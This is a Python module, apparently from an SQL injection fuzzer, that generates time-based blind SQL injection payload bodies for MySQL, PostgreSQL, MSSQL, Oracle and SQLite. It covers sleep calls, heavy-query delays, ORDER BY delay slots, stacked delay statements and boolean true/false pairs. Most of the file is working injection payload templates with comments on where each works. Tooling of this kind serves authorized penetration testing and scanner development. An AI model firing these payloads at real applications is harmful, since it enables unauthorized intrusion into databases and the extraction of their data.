"""Builds the DBMS-specific *bodies* of payloads: delay conditions, boolean
pairs, value-yielding time expressions, and stacked statements.

The crucial correctness rule lives here: a delay can only be placed inline after
OR/AND when the DBMS exposes a delay primitive that is an *expression*. MSSQL's
WAITFOR is a *statement*, so its inline form is a heavy query instead, and
WAITFOR is only offered as a stacked statement (see primitives.py).
"""

from typing import List, Optional, Tuple

from injfuzz.engines.sqli import primitives as P


def _fmt(template: str, delay: int) -> str:
    return template.format(d=delay, d_ms=delay * 1000, r=P.RND, s=P.RSTR)


def inline_time_conditions(db: str, delay: int) -> List[str]:
    """Expressions valid after `OR`/`AND` that cause a delay.

    Returns [] when no inline (in-WHERE) delay is realistic for the DBMS.
    """
    fam = P.family(db)
    if fam == "mysql":
        templates = [
            "SLEEP({d})",
            "IF(1=1,SLEEP({d}),0)",
            "(SELECT {r} FROM (SELECT(SLEEP({d})))x)",
        ]
    elif fam == "postgres":
        # pg_sleep returns void -> wrap in a value-yielding subselect to compare.
        templates = ["{r}=(SELECT {r} FROM PG_SLEEP({d}))"]
    elif fam == "mssql":
        # No inline WAITFOR (it is a statement). Inline delay = heavy query.
        templates = [
            "{r}=(SELECT COUNT(*) FROM sysusers AS sys1,sysusers AS sys2,"
            "sysusers AS sys3,sysusers AS sys4,sysusers AS sys5,sysusers AS sys6,"
            "sysusers AS sys7)"
        ]
    elif fam == "oracle":
        # RECEIVE_MESSAGE returns a NUMBER, so it sits directly in a comparison.
        templates = ["{r}=DBMS_PIPE.RECEIVE_MESSAGE('{s}',{d})"]
    elif fam == "sqlite":
        # No sleep function -> heavy RANDOMBLOB hash.
        templates = ["{r}=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB({d}00000000/2))))"]
    else:
        expr = P.GENERIC_TIME_EXPR.get(fam)
        if not expr:
            return []
        templates = ["{r}=" + expr]
    return [_fmt(t, delay) for t in templates]


def time_expr(db: str, delay: int) -> List[str]:
    """Value-yielding delay expressions for expression contexts (SELECT/func arg)."""
    fam = P.family(db)
    if fam == "mysql":
        templates = ["SLEEP({d})", "IF(1=1,SLEEP({d}),0)"]
    elif fam == "postgres":
        templates = ["(SELECT {r} FROM PG_SLEEP({d}))"]
    elif fam == "mssql":
        templates = [
            "(SELECT COUNT(*) FROM sysusers AS sys1,sysusers AS sys2,"
            "sysusers AS sys3,sysusers AS sys4,sysusers AS sys5,sysusers AS sys6,"
            "sysusers AS sys7)"
        ]
    elif fam == "oracle":
        templates = ["DBMS_PIPE.RECEIVE_MESSAGE('{s}',{d})"]
    elif fam == "sqlite":
        templates = ["LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB({d}00000000/2))))"]
    else:
        expr = P.GENERIC_TIME_EXPR.get(fam)
        if not expr:
            return []
        templates = [expr]
    return [_fmt(t, delay) for t in templates]


def order_by_time_exprs(db: str, delay: int) -> List[str]:
    """Delay expressions usable in an ORDER BY positional/CASE slot.

    Empty for DBMS that can only delay via a stacked statement (MSSQL) or that
    have no source-verified ORDER BY time vector (SQLite).
    """
    fam = P.family(db)
    if fam == "mysql":
        templates = ["SLEEP({d})", "IF(1=1,SLEEP({d}),1)"]
    elif fam == "postgres":
        templates = ["(SELECT 1 FROM pg_sleep({d}))"]
    elif fam == "oracle":
        templates = ["DBMS_PIPE.RECEIVE_MESSAGE('{s}',{d})"]
    elif fam in ("mssql", "sqlite"):
        return []
    else:
        expr = P.GENERIC_TIME_EXPR.get(fam)
        if not expr:
            return []
        templates = [expr]
    return [_fmt(t, delay) for t in templates]


def stacked_delay(db: str, delay: int) -> Optional[str]:
    """The stacked-query delay statement, or None if the DBMS has no sleep."""
    template = P.stacked_delay_template(db)
    if template is None:
        return None
    return _fmt(template, delay)


def boolean_pairs() -> List[Tuple[str, bool]]:
    """Generic differential boolean conditions (true, false)."""
    return [("1=1", True), ("1=2", False)]


def concat_op(db: str) -> str:
    """String concatenation operator, used to inject inline without breaking out.

    `||` is ANSI concat (PostgreSQL/Oracle/SQLite, and on MySQL it harmlessly acts
    as logical OR which still evaluates the delay); MSSQL/Sybase use `+`.
    """
    if P.family(db) == "mssql":
        return "+"
    return "||"
